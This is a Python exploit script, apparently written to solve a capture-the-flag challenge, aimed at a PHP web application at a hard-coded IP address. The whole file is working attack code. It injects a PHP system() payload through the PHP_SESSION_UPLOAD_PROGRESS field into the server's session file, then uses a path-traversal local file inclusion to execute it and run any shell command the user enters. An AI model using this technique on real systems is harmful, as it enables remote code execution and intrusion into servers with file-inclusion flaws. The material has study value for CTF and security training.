import requests
import time
import re

# 1. Get command from user
cmd = input("Enter command to run (e.g., 'ls' or 'cat /home/ctfplayer/flag.txt'): ")

# 2. Configuration
TARGET_URL = "http://3.1.224.56:10050/index.php"

# 3. Create session
s = requests.Session()

# 4. Upload payload
payload_data = {
    "PHP_SESSION_UPLOAD_PROGRESS": "<?php system('" + cmd + "'); ?>"
}

files = {
    "file": ("dummy.jpg", b"\x00\x00")
}

print("[*] Uploading payload...")
try:
    s.post(
        TARGET_URL + "?page=feedback.php",
        data=payload_data,
        files=files
    )
except Exception as e:
    print(f"[!] Error during upload: {e}")
    exit(1)

# Wait to ensure file write
time.sleep(1)

# 5. Trigger payload
session_id = s.cookies.get("PHPSESSID")
if not session_id:
    print("[!] No PHPSESSID found.")
    exit(1)

lfi_url = f"{TARGET_URL}?page=docs/../../../../tmp/sess_{session_id}"
print(f"[*] Tricking server to include: {lfi_url}")

response = s.get(lfi_url)

# 6. Debug Output
print("\n[+] HTTP Status Code:", response.status_code)
print("\n[+] Raw Response Body (First 2000 chars):")
print(response.text[:2000])

# Check for common error signs
if "Warning" in response.text or "Error" in response.text:
    print("\n[!] Possible PHP Warning/Error detected in response.")
    
# Try to find pre tags again just in case
pre_match = re.search(r'<pre>(.*?)</pre>', response.text, re.DOTALL)
if pre_match:
    print("\n[+] Found <pre> tag content:")
    print(pre_match.group(1))